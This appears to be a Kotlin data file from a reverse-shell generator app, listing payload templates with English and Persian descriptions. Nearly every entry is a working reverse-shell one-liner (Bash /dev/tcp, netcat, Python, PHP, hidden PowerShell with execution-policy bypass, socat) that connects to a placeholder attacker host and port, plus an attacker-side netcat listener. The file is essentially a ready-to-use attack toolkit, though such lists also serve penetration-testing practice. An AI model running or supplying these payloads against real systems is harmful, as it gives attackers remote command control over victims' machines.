package com.example.data

import com.example.model.ReverseShellPayload

object PayloadsData {
    val payloads: List<ReverseShellPayload> = listOf(
        ReverseShellPayload(
            id = "bash_i",
            name = "Bash -i Interactive",
            language = "Bash",
            template = "bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1",
            descriptionEn = "Standard Linux interactive bash reverse shell using /dev/tcp.",
            descriptionFa = "شل معکوس تعاملی استاندارد لینوکس با استفاده از سوکت /dev/tcp."
        ),
        ReverseShellPayload(
            id = "bash_196",
            name = "Bash 196 Redirection",
            language = "Bash",
            template = "0<&196;exec 196<>/dev/tcp/{LHOST}/{LPORT}; sh <&196 >&196 2>&196",
            descriptionEn = "File descriptor redirection reverse shell, useful when standard redirection is blocked.",
            descriptionFa = "شل معکوس با هدایت توصیف‌کننده فایل ۱۹۶ (کاربردی هنگام فیلتر بودن ریدایرکت‌های عادی)."
        ),
        ReverseShellPayload(
            id = "nc_mkfifo",
            name = "Netcat Traditional (mkfifo)",
            language = "Netcat",
            template = "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {LHOST} {LPORT} >/tmp/f",
            descriptionEn = "Netcat reverse shell using FIFO pipe. Works on almost any Linux distribution even without -e flag.",
            descriptionFa = "شل معکوس نت‌کت با پایپ موقت FIFO که روی تمام نسخه‌های لینوکس بدون نیاز به فلگ -e کار می‌کند."
        ),
        ReverseShellPayload(
            id = "nc_e",
            name = "Netcat with -e",
            language = "Netcat",
            template = "nc -e /bin/bash {LHOST} {LPORT}",
            descriptionEn = "Classic Netcat execution flag (available on traditional nc build).",
            descriptionFa = "شل کلاسیک نت‌کت با پارامتر -e برای ارسال مستقیم بش به سرور شنود."
        ),
        ReverseShellPayload(
            id = "python3_socket",
            name = "Python 3 Socket",
            language = "Python",
            template = "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{LHOST}\",{LPORT}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"/bin/bash\")'",
            descriptionEn = "Python 3 reverse shell with PTY spawn for a full interactive TTY session.",
            descriptionFa = "شل پایتون ۳ با ایجاد ترمینال تعاملی کامل TTY."
        ),
        ReverseShellPayload(
            id = "php_proc_open",
            name = "PHP proc_open",
            language = "PHP",
            template = "php -r '\$sock=fsockopen(\"{LHOST}\",{LPORT});\$proc=proc_open(\"/bin/sh -i\", array(0=>\$sock, 1=>\$sock, 2=>\$sock),\$pipes);'",
            descriptionEn = "Reliable PHP reverse shell one-liner using proc_open.",
            descriptionFa = "شل تک‌خطی قدرتمند PHP با proc_open برای نفوذ به سرورهای وب."
        ),
        ReverseShellPayload(
            id = "powershell_tcp",
            name = "PowerShell Base64 TCP",
            language = "PowerShell",
            template = "powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient(\"{LHOST}\",{LPORT});\$stream = \$client.GetStream();[byte[]]\$bytes = 0..65535|%{0};while((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0){\$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0, \$i);\$sendback = (iex \$data 2>&1 | Out-String );\$sendback2 = \$sendback + \"PS \" + (pwd).Path + \"> \";\$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback2);\$stream.Write(\$sendbyte,0,\$sendbyte.Length);\$stream.Flush()};\$client.Close()",
            descriptionEn = "Native Windows PowerShell reverse shell without requiring third-party tools.",
            descriptionFa = "شل معکوس بومی ویندوز پاورشل بدون نیاز به هیچ ابزار جانبی."
        ),
        ReverseShellPayload(
            id = "socat_tty",
            name = "Socat Fully Interactive",
            language = "Socat",
            template = "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{LHOST}:{LPORT}",
            descriptionEn = "Socat TTY shell with terminal resize, signals, and tab-completion support.",
            descriptionFa = "شل کامل سوکت با پشتیبانی کلیدهای تب، سیگنال‌ها و اندازه ترمینال."
        ),
        ReverseShellPayload(
            id = "listener_nc",
            name = "Netcat Catch Listener",
            language = "Listener",
            template = "nc -lvnp {LPORT}",
            descriptionEn = "Host listener command to catch any incoming reverse shell connection.",
            descriptionFa = "دستور آماده‌باش در سیستم مهاجم برای دریافت اتصال شل معکوس."
        )
    )
}
